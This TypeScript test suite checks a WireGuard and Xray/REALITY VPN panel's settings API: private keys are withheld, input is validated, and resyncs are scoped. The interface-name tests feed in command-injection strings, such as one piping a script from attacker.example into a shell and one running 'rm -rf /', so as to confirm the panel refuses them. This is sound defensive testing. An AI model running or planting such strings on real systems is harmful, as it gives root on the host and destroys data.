import { after, before, describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { call, startWithAdmin, type Instance } from './helpers';

describe('the settings endpoint never hands out a secret', () => {
  let app: Instance;
  let admin: { token: string; id: string };
  before(async () => { ({ app, admin } = await startWithAdmin()); });
  after(async () => { await app.stop(); });

  test('neither private key reaches the browser', async () => {
    // getServerSettings() returns the whole settings table, which holds the
    // WireGuard server key and the REALITY key. The endpoint used to strip one
    // of them by name and shipped the other for months.
    const res = await call(app, 'GET', '/api/settings', { token: admin.token });
    assert.equal(res.status, 200);

    const keys = Object.keys(res.body);
    assert.ok(!keys.includes('private_key'), 'the WireGuard private key was served');
    assert.ok(!keys.includes('xray_private_key'), 'the REALITY private key was served');
    assert.ok(
      !keys.some((k) => k.includes('private')),
      `something private-looking was served: ${keys.join(', ')}`
    );
  });

  test('but the REALITY public key does, since every client link carries it', async () => {
    const res = await call(app, 'GET', '/api/settings', { token: admin.token });
    assert.ok(res.body.xray_public_key, 'the public key is missing from the settings payload');
  });
});

describe('WireGuard settings validation', () => {
  let app: Instance;
  let admin: { token: string; id: string };
  before(async () => { ({ app, admin } = await startWithAdmin()); });
  after(async () => { await app.stop(); });

  test('a shell payload in the interface name is refused', async () => {
    // These end up in wg0.conf, whose PostUp lines wg-quick hands to a shell.
    // This is the difference between "panel admin" and "root on the host".
    for (const network_interface of [
      'eth0; curl attacker.example | sh',
      '$(id)',
      '`id`',
      'eth0 && rm -rf /',
      'eth0\nPostUp = id',
      'a'.repeat(16)
    ]) {
      const res = await call(app, 'PUT', '/api/settings', {
        token: admin.token,
        body: { network_interface }
      });
      assert.equal(res.status, 400, `accepted interface ${JSON.stringify(network_interface)}`);
    }
  });

  test('a valid interface name is accepted', async () => {
    for (const network_interface of ['eth0', 'ens3', 'enp0s3', 'br-1a2b3c']) {
      const res = await call(app, 'PUT', '/api/settings', {
        token: admin.token,
        body: { network_interface }
      });
      assert.equal(res.status, 200, `rejected valid interface ${network_interface}`);
    }
  });

  test('the subnet, DNS, endpoint and port are checked', async () => {
    const bad: Record<string, unknown>[] = [
      { address: '10.8.0.1' },
      { address: 'not-a-subnet' },
      { address: '10.8.0.1/24; id' },
      { dns: '1.1.1.1; id' },
      { dns: 'nameserver' },
      { endpoint: 'host name with spaces' },
      { endpoint: 'a"b' },
      { port: '0' },
      { port: '65536' },
      { port: 'http' }
    ];
    for (const body of bad) {
      const res = await call(app, 'PUT', '/api/settings', { token: admin.token, body });
      assert.equal(res.status, 400, `accepted ${JSON.stringify(body)}`);
    }

    const good = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { address: '10.9.0.1/24', dns: '9.9.9.9, 1.1.1.1', endpoint: 'vpn.example.com', port: '51821' }
    });
    assert.equal(good.status, 200);
  });
});

describe('REALITY settings', () => {
  let app: Instance;
  let admin: { token: string; id: string };
  before(async () => { ({ app, admin } = await startWithAdmin()); });
  after(async () => { await app.stop(); });

  test('a malformed masquerade target is refused', async () => {
    for (const xray_dest of [
      'www.microsoft.com',
      'www.microsoft.com:99999',
      'www.microsoft.com:443;id',
      ':443',
      'a b:443'
    ]) {
      const res = await call(app, 'PUT', '/api/settings', {
        token: admin.token,
        body: { xray_dest }
      });
      assert.equal(res.status, 400, `accepted dest ${JSON.stringify(xray_dest)}`);
    }
  });

  test('a short ID must be hex in pairs, and empty is legal', async () => {
    for (const xray_short_id of ['abc', 'zzzz', '0'.repeat(18), 'ab cd']) {
      const res = await call(app, 'PUT', '/api/settings', {
        token: admin.token,
        body: { xray_short_id }
      });
      assert.equal(res.status, 400, `accepted short ID ${JSON.stringify(xray_short_id)}`);
    }

    // Empty means "accept any", so it must survive the write rather than being
    // skipped as a falsy value.
    const cleared = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { xray_short_id: '' }
    });
    assert.equal(cleared.status, 200);

    const read = await call(app, 'GET', '/api/settings', { token: admin.token });
    assert.equal(read.body.xray_short_id, '', 'an empty short ID was not stored');
  });

  test('the REALITY port cannot collide with a port this server already uses', async () => {
    const settings = await call(app, 'GET', '/api/settings', { token: admin.token });
    const panelPort = new URL(app.baseUrl).port;

    const collide = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { xray_port: panelPort }
    });
    assert.equal(collide.status, 400, 'the panel port was accepted as the REALITY port');

    const grpc = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { xray_port: '10085' }
    });
    assert.equal(grpc.status, 400, 'the Xray API port was accepted as the REALITY port');

    assert.ok(settings.body.xray_port, 'no REALITY port is configured at all');
  });

  test('valid REALITY settings are stored', async () => {
    const res = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { xray_dest: 'www.apple.com:443', xray_sni: 'www.apple.com', xray_short_id: 'a1b2c3d4' }
    });
    assert.equal(res.status, 200);

    const read = await call(app, 'GET', '/api/settings', { token: admin.token });
    assert.equal(read.body.xray_dest, 'www.apple.com:443');
    assert.equal(read.body.xray_sni, 'www.apple.com');
    assert.equal(read.body.xray_short_id, 'a1b2c3d4');
  });
});

describe('only what changed gets resynced', () => {
  let app: Instance;
  let admin: { token: string; id: string };
  before(async () => { ({ app, admin } = await startWithAdmin()); });
  after(async () => { await app.stop(); });

  const xraySyncs = (log: string) => (log.match(/Xray config written/g) ?? []).length;
  const wgSyncs = (log: string) => (log.match(/generated config file/g) ?? []).length;

  test('saving the form unchanged touches neither plane', async () => {
    // The panel submits every field on every save, so "was this sent?" says
    // nothing. Without comparing against the stored value, editing DNS would
    // restart Xray and drop every live VLESS session with it.
    const current = await call(app, 'GET', '/api/settings', { token: admin.token });

    const beforeXray = xraySyncs(app.log());
    const beforeWg = wgSyncs(app.log());

    const res = await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: current.body
    });
    assert.equal(res.status, 200);

    assert.equal(xraySyncs(app.log()), beforeXray, 'an unchanged save resynced Xray');
    assert.equal(wgSyncs(app.log()), beforeWg, 'an unchanged save resynced WireGuard');
  });

  test('changing DNS resyncs WireGuard only', async () => {
    const current = await call(app, 'GET', '/api/settings', { token: admin.token });
    const beforeXray = xraySyncs(app.log());
    const beforeWg = wgSyncs(app.log());

    await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { ...current.body, dns: '8.8.4.4' }
    });

    assert.ok(wgSyncs(app.log()) > beforeWg, 'a DNS change did not reach WireGuard');
    assert.equal(xraySyncs(app.log()), beforeXray, 'a DNS change restarted Xray');
  });

  test('changing the SNI resyncs Xray only', async () => {
    const current = await call(app, 'GET', '/api/settings', { token: admin.token });
    const beforeXray = xraySyncs(app.log());
    const beforeWg = wgSyncs(app.log());

    await call(app, 'PUT', '/api/settings', {
      token: admin.token,
      body: { ...current.body, xray_sni: 'www.bing.com', xray_dest: 'www.bing.com:443' }
    });

    assert.ok(xraySyncs(app.log()) > beforeXray, 'an SNI change did not reach Xray');
    assert.equal(wgSyncs(app.log()), beforeWg, 'an SNI change bounced the WireGuard interface');
  });
});
